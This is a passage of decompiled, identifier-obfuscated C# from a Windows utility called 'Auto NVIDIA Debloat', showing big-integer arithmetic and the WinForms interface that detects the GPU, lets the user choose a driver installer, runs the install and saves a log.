			return new _0005_200B(1, new int[2] { num, num2 }, _0006: false);
		}
		if (num2 != 0)
		{
			return new _0005_200B(1, new int[1] { num2 }, _0006: false);
		}
		return _0005_200B._000E;
	}

	public static _0005_200B _000E(ulong _0008)
	{
		return _0005_200B._0008(_0008);
	}

	private static int[] _0008(int[] _0008, int[] _000E)
	{
		int i;
		for (i = 0; i < _0008.Length && _0008[i] == 0; i++)
		{
		}
		int j;
		for (j = 0; j < _000E.Length && _000E[j] == 0; j++)
		{
		}
		int num = _0005_200B._000E(i, _0008, j, _000E);
		if (num > 0)
		{
			int num2 = _0005_200B._0008(1, j, _000E);
			int num3 = _0005_200B._0008(1, i, _0008);
			int num4 = num3 - num2;
			int k = 0;
			int num5 = num2;
			int[] array;
			if (num4 > 0)
			{
				array = _0005_200B._0008(_000E, num4);
				num5 += num4;
			}
			else
			{
				int num6 = _000E.Length - j;
				array = new int[num6];
				Array.Copy(_000E, j, array, 0, num6);
			}
			while (true)
			{
				if (num5 < num3 || _0005_200B._000E(i, _0008, k, array) >= 0)
				{
					_0005_200B._0008(i, _0008, k, array);
					while (_0008[i] == 0)
					{
						if (++i == _0008.Length)
						{
							return _0008;
						}
					}
					num3 = 32 * (_0008.Length - i - 1) + _0005_200B._000E(_0008[i]);
					if (num3 <= num2)
					{
						if (num3 < num2)
						{
							return _0008;
						}
						num = _0005_200B._000E(i, _0008, j, _000E);
						if (num <= 0)
						{
							break;
						}
					}
				}
				num4 = num5 - num3;
				if (num4 == 1)
				{
					int num7 = array[k] >>> 1;
					uint num8 = (uint)_0008[i];
					if ((uint)num7 > num8)
					{
						num4++;
					}
				}
				if (num4 < 2)
				{
					_0005_200B._0008(k, array);
					num5--;
				}
				else
				{
					_0005_200B._0008(k, array, num4);
					num5 -= num4;
				}
				for (; array[k] == 0; k++)
				{
				}
			}
		}
		if (num == 0)
		{
			Array.Clear(_0008, i, _0008.Length - i);
		}
		return _0008;
	}

	private _0005_200B _0008(_0005_200B _0008)
	{
		if (_0005 == 0)
		{
			return _0005_200B._000E;
		}
		if (_000E(0, _0002, 0, _0008._0002) < 0)
		{
			return this;
		}
		int[] array = (int[])_0002.Clone();
		array = _0005_200B._0008(array, _0008._0002);
		return new _0005_200B(_0005, array, _0006: true);
	}

	private static int[] _0008(int[] _0008)
	{
		int[] array = new int[_0008.Length];
		Buffer.BlockCopy(_0008, 0, array, 0, _0008.Length * 4);
		return array;
	}
}
internal enum _0006_0003
{

}
internal sealed class _0006_0010 : Control
{
	internal enum _0008
	{

	}

	private string m__0008 = string.Empty;

	private _0008 _000E;

	internal _0006_0010()
	{
		DoubleBuffered = true;
		SetStyle(ControlStyles.ResizeRedraw, value: true);
	}

	internal void _0008(string _0008, _0008 _000E)
	{
		if (!(this.m__0008 == (_0008 ?? string.Empty)) || this._000E != _000E)
		{
			this.m__0008 = _0008 ?? string.Empty;
			this._000E = _000E;
			Invalidate();
		}
	}

	protected override void OnPaint(PaintEventArgs _0008)
	{
		Graphics graphics = _0008.Graphics;
		SolidBrush solidBrush = new SolidBrush(BackColor);
		try
		{
			graphics.FillRectangle(solidBrush, base.ClientRectangle);
		}
		finally
		{
			((IDisposable)solidBrush).Dispose();
		}
		_0005_2007_200B._0008(graphics);
		Font font = _0006_2006_200B._0008(12f, (_000F_0010)400);
		float num = _0005_2007_200B._0008(graphics, font);
		float num2 = ((float)base.Height - num) / 2f;
		float num3 = 0f;
		Color color = ((_000E == (_0008)2) ? Color.FromArgb(220, 220, 220) : Color.FromArgb(106, 106, 106));
		if (_000E == (_0008)0)
		{
			using (Pen pen = new Pen(color, 1.8f)
			{
				StartCap = LineCap.Round,
				EndCap = LineCap.Round,
				LineJoin = LineJoin.Round
			})
			{
				graphics.DrawLines(pen, new PointF[3]
				{
					new PointF(1f, (float)base.Height / 2f),
					new PointF(4.5f, (float)base.Height / 2f + 3.5f),
					new PointF(11f, (float)base.Height / 2f - 3.5f)
				});
			}
			num3 = 18f;
		}
		SolidBrush solidBrush2 = new SolidBrush(color);
		try
		{
			_0005_2007_200B._0008(graphics, _0005_2007_200B._0008(graphics, this.m__0008, font, Math.Max(1f, (float)base.Width - num3), 0f), font, solidBrush2, num3, num2);
		}
		finally
		{
			((IDisposable)solidBrush2).Dispose();
		}
	}
}
internal sealed class _0006_0016 : Control
{
	private enum _0003
	{

	}

	[StructLayout(LayoutKind.Auto)]
	private struct _0006 : IAsyncStateMachine
	{
		public int _0008;

		public AsyncVoidMethodBuilder _000E;

		public _0006_0016 _0006;

		private int _0003;

		private TaskAwaiter<int> _0002;

		private void MoveNext()
		{
			int num = _0008;
			_0006_0016 obj = _0006;
			try
			{
				if (num == 0)
				{
					goto IL_00e3;
				}
				if (obj._000F_2001 == (_0003)0 && (obj._0006_2001 != 1 || (obj._0003_2001.Length != 0 && File.Exists(obj._0003_2001)) || obj._0003()))
				{
					obj._0006_2004.Clear();
					for (int i = 0; i < obj._000E_200A.Length; i++)
					{
						obj._000E_200A[i] = 0f;
						obj._0006_200A[i] = false;
					}
					obj._0003_200A = -1;
					obj._0002_200A = -1.0;
					obj._0005_200A = string.Empty;
					obj._000F_200A = (obj._0008_2008 = 0f);
					obj._000E_2008 = false;
					obj._000F_2001 = (_0003)1;
					obj._0003_2006 = new CancellationTokenSource();
					obj._0005();
					_0003 = -1;
					goto IL_00e3;
				}
				goto end_IL_000e;
				IL_00e3:
				try
				{
					TaskAwaiter<int> awaiter;
					if (num != 0)
					{
						awaiter = _0003_2003_200B._0008(obj._0008(), obj._0008, obj._0008, obj._0003_2006.Token).GetAwaiter();
						if (!awaiter.IsCompleted)
						{
							num = (_0008 = 0);
							_0002 = awaiter;
							_000E.AwaitUnsafeOnCompleted(ref awaiter, ref this);
							return;
						}
					}
					else
					{
						awaiter = _0002;
						_0002 = default(TaskAwaiter<int>);
						num = (_0008 = -1);
					}
					int result = awaiter.GetResult();
					_0003 = result;
				}
				catch (Exception ex)
				{
					obj._000E("[X] " + ex.Message);
				}
				if (!obj.IsDisposed)
				{
					obj._0003_2004 = _0003;
					obj._0003();
					obj._000F_2001 = (_0003)2;
					obj._0005();
				}
				end_IL_000e:;
			}
			catch (Exception exception)
			{
				_0008 = -2;
				_000E.SetException(exception);
				return;
			}
			_0008 = -2;
			_000E.SetResult();
		}

		void IAsyncStateMachine.MoveNext()
		{
			//ILSpy generated this explicit interface implementation from .override directive in MoveNext
			this.MoveNext();
		}

		[DebuggerHidden]
		private void SetStateMachine(IAsyncStateMachine _0008)
		{
			_000E.SetStateMachine(_0008);
		}

		void IAsyncStateMachine.SetStateMachine(IAsyncStateMachine _0008)
		{
			//ILSpy generated this explicit interface implementation from .override directive in SetStateMachine
			this.SetStateMachine(_0008);
		}
	}

	private sealed class _0008
	{
		public string _0008;

		public bool _000E;

		internal void _0008()
		{
			_0002_2003_200B._0008(out var text, out var flag);
			this._0008 = text;
			_000E = flag;
		}
	}

	[StructLayout(LayoutKind.Auto)]
	private struct _000E : IAsyncStateMachine
	{
		public int _0008;

		public AsyncVoidMethodBuilder _000E;

		public _0006_0016 _0006;

		private _0008 _0003;

		private TaskAwaiter _0002;

		private void MoveNext()
		{
			int num = _0008;
			_0006_0016 obj = _0006;
			try
			{
				if (num != 0)
				{
					_0003 = new _0008();
					_0003._0008 = string.Empty;
					_0003._000E = false;
				}
				try
				{
					TaskAwaiter awaiter;
					if (num != 0)
					{
						awaiter = Task.Run((Action)_0003._0008).GetAwaiter();
						if (!awaiter.IsCompleted)
						{
							num = (_0008 = 0);
							_0002 = awaiter;
							_000E.AwaitUnsafeOnCompleted(ref awaiter, ref this);
							return;
						}
					}
					else
					{
						awaiter = _0002;
						_0002 = default(TaskAwaiter);
						num = (_0008 = -1);
					}
					awaiter.GetResult();
				}
				catch
				{
				}
				if (!obj.IsDisposed)
				{
					obj._0008_2004 = (_0003._0008 ?? string.Empty).Trim();
					if (obj._0008_2004.Length == 0)
					{
						obj._0008_2004 = _0006_2007_2002._0008("NVIDIA GPU not detected", "GPU NVIDIA não detectada", "GPU NVIDIA no detectada");
					}
					obj._000E_2004 = (_0003._000E ? _0006_2007_2002._0008("NOTEBOOK", "NOTEBOOK", "PORTÁTIL") : _0006_2007_2002._0008("DESKTOP", "DESKTOP", "ESCRITORIO"));
					obj._0005();
				}
			}
			catch (Exception exception)
			{
				_0008 = -2;
				_0003 = null;
				_000E.SetException(exception);
				return;
			}
			_0008 = -2;
			_0003 = null;
			_000E.SetResult();
		}

		void IAsyncStateMachine.MoveNext()
		{
			//ILSpy generated this explicit interface implementation from .override directive in MoveNext
			this.MoveNext();
		}

		[DebuggerHidden]
		private void SetStateMachine(IAsyncStateMachine _0008)
		{
			_000E.SetStateMachine(_0008);
		}

		void IAsyncStateMachine.SetStateMachine(IAsyncStateMachine _0008)
		{
			//ILSpy generated this explicit interface implementation from .override directive in SetStateMachine
			this.SetStateMachine(_0008);
		}
	}

	internal static readonly Color _0008 = Color.FromArgb(16, 16, 16);

	private static readonly Color m__000E = Color.FromArgb(39, 39, 39);

	private static readonly Color m__0006 = Color.FromArgb(26, 26, 26);

	private static readonly Color m__0003 = Color.FromArgb(232, 232, 232);

	private static readonly Color m__0002 = Color.FromArgb(106, 106, 106);

	private static readonly Color m__0005 = Color.FromArgb(58, 58, 58);

	private static readonly Color m__000F = Color.FromArgb(10, 10, 10);

	private static readonly Color _0008_2001 = Color.FromArgb(242, 242, 242);

	private static readonly Color _000E_2001 = Color.FromArgb(15, 15, 15);

	private int _0006_2001;

	private string _0003_2001 = string.Empty;

	private int _0002_2001;

	private readonly bool[] _0005_2001 = new bool[3];

	private _0003 _000F_2001;

	private string _0008_2004 = string.Empty;

	private string _000E_2004 = string.Empty;

	private readonly List<string> _0006_2004 = new List<string>();

	private int _0003_2004;

	private readonly _0003_2009_2002 _0002_2004;

	private _0003_2008_2007 _0005_2004;

	private int _000F_2004;

	private float _0008_2006;

	private int _000E_2006 = -1;

	private readonly Dictionary<int, float> _0006_2006 = new Dictionary<int, float>();

	private CancellationTokenSource _0003_2006;

	private readonly Dictionary<int, Rectangle> _0002_2006 = new Dictionary<int, Rectangle>();

	private Rectangle _0005_2006;

	private Action _000F_2006;

	private bool _0008_200A;

	private readonly float[] _000E_200A = new float[6];

	private readonly bool[] _0006_200A = new bool[6];

	private int _0003_200A = -1;

	private double _0002_200A = -1.0;

	private string _0005_200A = string.Empty;

	private float _000F_200A;

	private float _0008_2008;

	private bool _000E_2008;

	private readonly Dictionary<int, float> _0006_2008 = new Dictionary<int, float>();

	private float _0003_2008;

	private float _0002_2008;

	private static readonly int[] _0005_2008 = new int[7] { 1, 2, 5, 6, 7, 8, 9 };

	private readonly SolidBrush _000F_2008 = new SolidBrush(Color.Black);

	private readonly Pen _0008_2003 = new Pen(Color.Black);

	private string _000E_2003 = string.Empty;

	private bool _0006_2003;

	private bool _0003_2003;

	private int _0002_2003 = -1;

	private int _0005_2003 = -1;

	private readonly PointF[] _000F_2003 = new PointF[3];

	private static readonly string[] _0008_2002 = _0008();

	private static readonly Color _000E_2002 = Color.FromArgb(123, 191, 123);

	private static readonly Color _0006_2002 = Color.FromArgb(214, 109, 109);

	private readonly List<string> _0003_2002 = new List<string>();

	private readonly List<Color> _0002_2002 = new List<Color>();

	private bool _0005_2002 = true;

	private float _000F_2002 = -1f;

	internal _0006_0016()
	{
		SetStyle(ControlStyles.UserPaint | ControlStyles.ResizeRedraw | ControlStyles.AllPaintingInWmPaint | ControlStyles.OptimizedDoubleBuffer, value: true);
		DoubleBuffered = true;
		BackColor = _0006_0016._0008;
		_0002_2004 = new _0003_2009_2002(this, 0.42f);
	}

	internal void _0008(Action _0008)
	{
		Action action = _000F_2006;
		Action action2;
		do
		{
			action2 = action;
			Action value = (Action)Delegate.Combine(action2, _0008);
			action = Interlocked.CompareExchange(ref _000F_2006, value, action2);
		}
		while ((object)action != action2);
	}

	internal void _000E(Action _0008)
	{
		Action action = _000F_2006;
		Action action2;
		do
		{
			action2 = action;
			Action value = (Action)Delegate.Remove(action2, _0008);
			action = Interlocked.CompareExchange(ref _000F_2006, value, action2);
		}
		while ((object)action != action2);
	}

	internal int _0008()
	{
		return 660;
	}

	internal bool _0008()
	{
		return _0008_200A;
	}

	internal void _0008(bool _0008)
	{
		_0008_200A = _0008;
	}

	internal bool _000E()
	{
		return _000F_2001 == (_0003)1;
	}

	internal void _0008()
	{
		_0002_2004._0008(0f);
		_000E();
	}

	private async void _000E()
	{
		_0008 obj = new _0008
		{
			_0008 = string.Empty,
			_000E = false
		};
		try
		{
			await Task.Run((Action)obj._0008);
		}
		catch
		{
		}
		if (!base.IsDisposed)
		{
			_0008_2004 = (obj._0008 ?? string.Empty).Trim();
			if (_0008_2004.Length == 0)
			{
				_0008_2004 = _0006_2007_2002._0008("NVIDIA GPU not detected", "GPU NVIDIA não detectada", "GPU NVIDIA no detectada");
			}
			_000E_2004 = (obj._000E ? _0006_2007_2002._0008("NOTEBOOK", "NOTEBOOK", "PORTÁTIL") : _0006_2007_2002._0008("DESKTOP", "DESKTOP", "ESCRITORIO"));
			_0005();
		}
	}

	private _0005_2003_200B _0008()
	{
		return new _0005_2003_200B
		{
			_0008 = ((_0006_2001 == 1) ? _0003_2001 : string.Empty),
			_000E = ((_0002_2001 == 1) ? ((_000E_0016)1) : ((_000E_0016)0)),
			_0006 = _0005_2001[0],
			_0003 = _0005_2001[1],
			_0002 = _0005_2001[2],
			_0005 = false,
			_000F = true,
			_0008_2001 = true
		};
	}

	private float _0008(int _0008)
	{
		if (!_0006_2008.TryGetValue(_0008, out var value))
		{
			if (!(_000E(_0008) > 0.5f))
			{
				return 0f;
			}
			return 1f;
		}
		return value;
	}

	private float _000E(int _0008)
	{
		switch (_0008)
		{
		case 1:
			if (_0006_2001 != 0)
			{
				return 0f;
			}
			return 1f;
		case 2:
			if (_0006_2001 != 1)
			{
				return 0f;
			}
			return 1f;
		case 5:
			if (_0002_2001 != 0)
			{
				return 0f;
			}
			return 1f;
		case 6:
			if (_0002_2001 != 1)
			{
				return 0f;
			}
			return 1f;
		case 7:
		case 8:
		case 9:
			if (!_0005_2001[_0008 - 7])
			{
				return 0f;
			}
			return 1f;
		default:
			return 0f;
		}
	}

	private SolidBrush _0008(Color _0008, int _000E)
	{
		_000F_2008.Color = _0006_0016._0008(_0008, _000E);
		return _000F_2008;
	}

	private Pen _0008(Color _0008, int _000E, float _0006)
	{
		_0008_2003.Color = _0006_0016._0008(_0008, _000E);
		_0008_2003.Width = _0006;
		_0008_2003.StartCap = LineCap.Flat;
		_0008_2003.EndCap = LineCap.Flat;
		_0008_2003.LineJoin = LineJoin.Miter;
		return _0008_2003;
	}

	private void _0008(_0008_2002_200B _0008)
	{
		if (base.IsDisposed || _0008 == null)
		{
			return;
		}
		try
		{
			if (base.InvokeRequired)
			{
				BeginInvoke(new Action<_0008_2002_200B>(this._0008), _0008);
				return;
			}
		}
		catch
		{
			return;
		}
		if (_0008._0002)
		{
			_000E_2008 = true;
			_0005();
		}
		else if (_0008._0008 >= 0 && _0008._0008 < 6)
		{
			if (_0008._0003)
			{
				_0006_200A[_0008._0008] = true;
				_0003_200A = _0008._0008;
				_0008_2008 = 1f;
				_0002_200A = -1.0;
				_0005_200A = string.Empty;
			}
			else
			{
				_0003_200A = _0008._0008;
				_0002_200A = _0008._000E;
				_0005_200A = _0008._0006 ?? string.Empty;
				_0008_2008 = ((_0008._000E >= 0.0) ? ((float)(_0008._000E / 100.0)) : 0f);
			}
			_0005();
		}
	}

	private async void _0006()
	{
		if (_000F_2001 == (_0003)0 && (_0006_2001 != 1 || (_0003_2001.Length != 0 && File.Exists(_0003_2001)) || _0003()))
		{
			_0006_2004.Clear();
			for (int i = 0; i < _000E_200A.Length; i++)
			{
				_000E_200A[i] = 0f;
				_0006_200A[i] = false;
			}
			_0003_200A = -1;
			_0002_200A = -1.0;
			_0005_200A = string.Empty;
			_000F_200A = (_0008_2008 = 0f);
			_000E_2008 = false;
			_000F_2001 = (_0003)1;
			_0003_2006 = new CancellationTokenSource();
			_0005();
			int num = -1;
			try
			{
				num = await _0003_2003_200B._0008(_0008(), _0008, _0008, _0003_2006.Token);
			}
			catch (Exception ex)
			{
				_000E("[X] " + ex.Message);
			}
			if (!base.IsDisposed)
			{
				_0003_2004 = num;
				_0003();
				_000F_2001 = (_0003)2;
				_0005();
			}
		}
	}

	private void _0008(string _0008)
	{
		if (base.IsDisposed)
		{
			return;
		}
		try
		{
			if (base.InvokeRequired)
			{
				BeginInvoke(new Action<string>(this._0008), _0008);
				return;
			}
		}
		catch
		{
			return;
		}
		_000E(_0008);
		_0005();
	}

	private void _0003()
	{
		try
		{
			string obj = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), "Honest", "NvClean");
			Directory.CreateDirectory(obj);
			string text = Path.Combine(obj, "nvclean-" + DateTime.Now.ToString("yyyyMMdd-HHmmss") + ".log");
			File.WriteAllLines(text, _0006_2004.ToArray(), new UTF8Encoding(encoderShouldEmitUTF8Identifier: false));
			_000E_2003 = text;
			_000E("[OK] " + _0006_2007_2002._0008("Log saved to: ", "Log salvo em: ", "Log guardado en: ") + text);
		}
		catch (Exception)
		{
		}
	}

	private void _000E(string _0008)
	{
		if (_0008 != null)
		{
			string text = _0008.TrimEnd();
			bool flag = text.StartsWith("~", StringComparison.Ordinal);
			if (flag)
			{
				text = text.Substring(1);
			}
			if (flag && _0006_2003 && _0006_2004.Count > 0)
			{
				_0006_2004[_0006_2004.Count - 1] = text;
			}
			else
			{
				_0006_2004.Add(text);
			}
			_0006_2003 = flag;
			_0005_2002 = true;
			if (_0006_2004.Count > 400)
			{
				_0006_2004.RemoveRange(0, 100);
			}
		}
	}

	internal bool _0006()
	{
		return _0003_2003;
	}

	private void _000E(bool _0008)
	{
		_0003_2003 = _0008;
	}

	private bool _0003()
	{
		_000E(_0008: true);
		try
		{
			Form form = FindForm();
			OpenFileDialog openFileDialog = new OpenFileDialog();
			try
			{
				openFileDialog.Title = _0006_2007_2002._0008("Select the NVIDIA driver installer", "Selecione o instalador do driver NVIDIA", "Selecciona el instalador del driver NVIDIA");
				openFileDialog.Filter = _0006_2007_2002._0008("NVIDIA installer", "Instalador NVIDIA", "Instalador NVIDIA") + " (*.exe)|*.exe";
				if (((form != null) ? openFileDialog.ShowDialog(form) : openFileDialog.ShowDialog()) != DialogResult.OK)
				{
					return false;
				}
				_0003_2001 = openFileDialog.FileName;
				return true;
			}
			finally
			{
				((IDisposable)openFileDialog).Dispose();
			}
		}
		catch (Exception)
		{
			return false;
		}
		finally
		{
			_000E(_0008: false);
			try
			{
				Form form2 = FindForm();
				if (form2 != null && !form2.IsDisposed)
				{
					form2.Activate();
				}
			}
			catch
			{
			}
		}
	}

	private void _0002()
	{
		if (_0002_2003 != base.Width || _0005_2003 != base.Height || _0002_2006.Count <= 0)
		{
			_0002_2003 = base.Width;
			_0005_2003 = base.Height;
			_0002_2006.Clear();
			int num = 104;
			num += 72;
			num += 26;
			_0002_2006[1] = new Rectangle(16, num, base.Width - 32, 44);
			num += 44;
			_0002_2006[2] = new Rectangle(16, num, base.Width - 32, 44);
			num += 44;
			int num2 = 104;
			int num3 = 26;
			_0005_2006 = new Rectangle(base.Width - 24 - num2, num + (44 - num3) / 2, num2, num3);
			num += 44;
			num += 26;
			_0002_2006[5] = new Rectangle(16, num, base.Width - 32, 50);
			num += 50;
			_0002_2006[6] = new Rectangle(16, num, base.Width - 32, 50);
			num += 50;
			num += 26;
			int num4 = 24;
			int[] array = new int[3] { 108, 82, 96 };
			for (int i = 0; i < 3; i++)
			{
				_0002_2006[7 + i] = new Rectangle(num4, num, array[i], 30);
				num4 += array[i] + 8;
			}
			num += 46;
			_0002_2006[13] = new Rectangle(16, num, base.Width - 32, 44);
			_0002_2006[12] = new Rectangle(base.Width - 24 - 150, base.Height - 20 - 34, 150, 34);
		}
	}

	private int _0008(Point _0008)
	{
		foreach (KeyValuePair<int, Rectangle> item in _0002_2006)
		{
			if (item.Value.Contains(_0008))
			{
				return item.Key;
			}
		}
		return -1;
	}

	private void _0005()
	{
		if (base.IsDisposed)
		{
			return;
		}
		if (!base.IsHandleCreated)
		{
			Invalidate();
			return;
		}
		if (!base.Visible)
		{
			if (_0005_2004 != null)
			{
				_0005_2004._0006();
			}
			return;
		}
		if (_0005_2004 == null)
		{
			_0005_2004 = new _0003_2008_2007(this, _000F);
		}
		if (!_0005_2004._0008())
		{
			_000F_2004 = Environment.TickCount;
			_0005_2004._000E();
		}
		Invalidate();
	}

	protected override void OnVisibleChanged(EventArgs _0008)
	{
		base.OnVisibleChanged(_0008);
		if (base.Visible)
		{
			_0005();
		}
	}

	private void _000F()
	{
		if (base.IsDisposed)
		{
			if (_0005_2004 != null)
			{
				_0005_2004._0006();
			}
			return;
		}
		int tickCount = Environment.TickCount;
		float num = (float)(tickCount - _000F_2004) / 1000f;
		_000F_2004 = tickCount;
		if (num <= 0f)
		{
			num = 0.016f;
		}
		if (num > 0.1f)
		{
			num = 0.1f;
		}
		bool flag = _0002_2004._0008();
		foreach (int item in new List<int>(_0006_2006.Keys))
		{
			float num2 = ((item == _000E_2006 && _000F_2001 == (_0003)0) ? 1f : 0f);
			float num3 = _0005_2007_200B._0008(_0006_2006[item], num2, 14f, num);
			if (Math.Abs(num3 - num2) < 0.004f)
			{
				num3 = num2;
			}
			else
			{
				flag = true;
			}
			_0006_2006[item] = num3;
		}
		if (_000F_2001 == (_0003)1)
		{
			_0008_2006 += num;
			flag = true;
		}
		for (int i = 0; i < _000E_200A.Length; i++)
		{
			float num4 = (_0006_200A[i] ? 1f : 0f);
			float num5 = _0005_2007_200B._0008(_000E_200A[i], num4, 12f, num);
			if (Math.Abs(num5 - num4) < 0.004f)
			{
				num5 = num4;
			}
			else
			{
				flag = true;
			}
			_000E_200A[i] = num5;
		}
		float num6 = Math.Max(0f, Math.Min(1f, _0008_2008));
		_000F_200A = _0005_2007_200B._0008(_000F_200A, num6, 10f, num);
		if (Math.Abs(_000F_200A - num6) > 0.003f)
		{
			flag = true;
		}
		for (int j = 0; j < _0005_2008.Length; j++)
		{
			int num7 = _0005_2008[j];
			float num8 = _000E(num7);
			if (!_0006_2008.TryGetValue(num7, out var value))
			{
				value = num8;
			}
			float num9 = _0005_2007_200B._0008(value, num8, 15f, num);
			if (Math.Abs(num9 - num8) < 0.004f)
			{
				num9 = num8;
			}
			else
			{
				flag = true;
			}
			_0006_2008[num7] = num9;
		}
		_0002_2008 = ((_000F_2001 == (_0003)0) ? 0f : 1f);
		_0003_2008 = _0005_2007_200B._0008(_0003_2008, _0002_2008, 11f, num);
		if (Math.Abs(_0003_2008 - _0002_2008) < 0.004f)
		{
			_0003_2008 = _0002_2008;
		}
		else
		{
			flag = true;
		}
		Invalidate();
		if (!flag && _0005_2004 != null)
		{
			_0005_2004._0006();
		}
	}

	private float _0006(int _0008)
	{
		if (!_0006_2006.TryGetValue(_0008, out var value))
		{
			return 0f;
		}
		return value;
	}

	protected override void OnMouseMove(MouseEventArgs _0008)
	{
		base.OnMouseMove(_0008);
		if (_000F_2001 != 0)
		{
			if (_000E_2006 != -1)
			{
				_000E_2006 = -1;
				Cursor = Cursors.Default;
				_0005();
			}
			if (_0002_2006.ContainsKey(12) && _0002_2006[12].Contains(_0008.Location) && _000F_2001 == (_0003)2)
			{
				Cursor = Cursors.Hand;
			}
			return;
		}
		int num = this._0008(_0008.Location);
		if (num != _000E_2006)
		{
			_000E_2006 = num;
			if (num >= 0 && !_0006_2006.ContainsKey(num))
			{
				_0006_2006[num] = 0f;
			}
			Cursor = ((num >= 0) ? Cursors.Hand : Cursors.Default);
			_0005();
		}
	}

	protected override void OnMouseLeave(EventArgs _0008)
	{
		base.OnMouseLeave(_0008);
		_000E_2006 = -1;
		Cursor = Cursors.Default;
		_0005();
	}

	protected override void OnMouseClick(MouseEventArgs _0008)
	{
		base.OnMouseClick(_0008);
		if (_0008.Button != MouseButtons.Left)
		{
			return;
		}
		if (_000F_2001 == (_0003)2)
		{
			if (_0002_2006.ContainsKey(12) && _0002_2006[12].Contains(_0008.Location))
			{
				_000F_2006?.Invoke();
			}
			return;
		}
		if (_000F_2001 == (_0003)1)
		{
			if (!_0002_2006.ContainsKey(12) || !_0002_2006[12].Contains(_0008.Location))
			{
				return;
			}
			try
			{
				if (_0003_2006 != null)
				{
					_0003_2006.Cancel();
				}
				return;
			}
			catch
			{
				return;
			}
		}
		int num = this._0008(_0008.Location);
		if (num < 0)
		{
			return;
		}
		switch (num)
		{
		case 1:
			_0006_2001 = 0;
			break;
		case 2:
			_0006_2001 = 1;
			_0003();
			break;
		case 5:
			_0002_2001 = 0;
			break;
		case 6:
			_0002_2001 = 1;
			break;
		case 12:
			_0006();
			return;
		default:
			if (num >= 7 && num < 10)
			{
				_0005_2001[num - 7] = !_0005_2001[num - 7];
			}
			break;
		}
		_0005();
	}

	private static Color _0008(Color _0008, int _000E)
	{
		return Color.FromArgb(_0008.A * _000E / 255, _0008.R, _0008.G, _0008.B);
	}

	protected override void OnPaintBackground(PaintEventArgs _0008)
	{
	}

	protected override void OnPaint(PaintEventArgs _0008)
	{
		Graphics graphics = _0008.Graphics;
		_0005_2007_200B._0008(graphics);
		_0002();
		SolidBrush solidBrush = new SolidBrush(_0006_0016._0008);
		try
		{
			graphics.FillRectangle(solidBrush, 0, 0, base.Width, base.Height);
		}
		finally
		{
			((IDisposable)solidBrush).Dispose();
		}
		using (GraphicsPath path = _0005_2007_200B._0008(new RectangleF(0.5f, 0.5f, (float)base.Width - 1f, (float)base.Height - 1f), this._0008() ? 0f : 13.5f))
		{
			Pen pen = new Pen(_0006_0016.m__000E);
			try
			{
				graphics.DrawPath(pen, path);
			}
			finally
			{
				((IDisposable)pen).Dispose();
			}
		}
		float num = _0005_2007_200B._0008(_0002_2004._0008());
		if (num < 0.02f)
		{
			return;
		}
		int num2 = (int)(255f * num);
		float num3 = (1f - num) * 10f;
		this._0008(graphics, num2, num3);
		float num4 = _0005_2007_200B._0008(_0003_2008);
		if (num4 < 0.995f)
		{
			int num5 = (int)((float)num2 * (1f - num4));
			if (num5 > 2)
			{
				_000E(graphics, num5, num3 - num4 * 18f);
			}
		}
		if (num4 > 0.005f)
		{
			int num6 = (int)((float)num2 * num4);
			float num7 = (1f - num4) * 18f;
			if (num6 > 2)
			{
				_0006(graphics, num6, num3 + num7);
				_0003(graphics, num6, num3 + num7);
			}
		}
		_0002(graphics, num2, num3);
	}

	private void _0008(Graphics _0008, int _000E, float _0006)
	{
		SolidBrush solidBrush = new SolidBrush(_0006_0016._0008(_0006_0016.m__0003, _000E));
		try
		{
			_0005_2007_200B._0008(_0008, "Auto NVIDIA Debloat", _0006_2006_200B._0008(22f, (_000F_0010)500), solidBrush, 24f, 24f + _0006);
		}
		finally
		{
			((IDisposable)solidBrush).Dispose();
		}
		Font font = _0006_2006_200B._0008(13f, (_000F_0010)400);
		string text = _0006_2007_2002._0008("Installs only the video driver and the NVIDIA Control Panel.", "Instala só o driver de vídeo e o NVIDIA Control Panel.", "Instala solo el driver de video y el NVIDIA Control Panel.");
		SolidBrush solidBrush2 = new SolidBrush(_0006_0016._0008(_0006_0016.m__0002, _000E));
		try
		{
			_0005_2007_200B._0008(_0008, _0005_2007_200B._0008(_0008, text, font, base.Width - 48, 0f), font, solidBrush2, 24f, 60f + _0006);
		}
		finally
		{
			((IDisposable)solidBrush2).Dispose();
		}
		RectangleF rectangleF = new RectangleF(24f, 104f + _0006, base.Width - 48, 56f);
		using (GraphicsPath path = _0005_2007_200B._0008(rectangleF, 4f))
		{
			SolidBrush solidBrush3 = new SolidBrush(_0006_0016._0008(_0006_0016.m__000F, _000E));
			try
			{
				Pen pen = new Pen(_0006_0016._0008(_0006_0016.m__0006, _000E));
				try
				{
					_0008.FillPath(solidBrush3, path);
					_0008.DrawPath(pen, path);
				}
				finally
				{
					((IDisposable)pen).Dispose();
				}
			}
			finally
			{
				((IDisposable)solidBrush3).Dispose();
			}
		}
		string text2 = ((_0008_2004.Length == 0) ? _0006_2007_2002._0008("Detecting…", "Detectando…", "Detectando…") : _0008_2004);
		Font font2 = _0006_2006_200B._0008(14f, (_000F_0010)400);
		SolidBrush solidBrush4 = new SolidBrush(_0006_0016._0008(_0006_0016.m__0003, _000E));
		try
		{
			_0005_2007_200B._0008(_0008, _0005_2007_200B._0008(_0008, text2, font2, rectangleF.Width - 130f, 0f), font2, solidBrush4, rectangleF.X + 14f, rectangleF.Y + 8f);
		}
		finally
		{
			((IDisposable)solidBrush4).Dispose();
		}
		SolidBrush solidBrush5 = new SolidBrush(_0006_0016._0008(_0006_0016.m__0002, _000E));
		try
		{
			_0005_2007_200B._0008(_0008, _0006_2007_2002._0008("Detected GPU", "GPU detectada", "GPU detectada"), _0006_2006_200B._0008(11.5f, (_000F_0010)400), solidBrush5, rectangleF.X + 14f, rectangleF.Y + 30f);
		}
		finally
		{
			((IDisposable)solidBrush5).Dispose();
		}
		if (_000E_2004.Length <= 0)
		{
			return;
		}
		Font font3 = _0006_2006_200B._0008(11.5f, (_000F_0010)500);
		float num = _0005_2007_200B._0008(_0008, _000E_2004, font3) + 20f;
		RectangleF rectangleF2 = new RectangleF(rectangleF.Right - num - 14f, rectangleF.Y + 15f, num, 26f);
		using (GraphicsPath path2 = _0005_2007_200B._0008(rectangleF2, 4f))
		{
			SolidBrush solidBrush6 = new SolidBrush(_0006_0016._0008(Color.FromArgb(28, 28, 28), _000E));
			try
			{
				_0008.FillPath(solidBrush6, path2);
			}
			finally
			{
				((IDisposable)solidBrush6).Dispose();
			}
		}
		SolidBrush solidBrush7 = new SolidBrush(_0006_0016._0008(_0006_0016.m__0003, _000E));
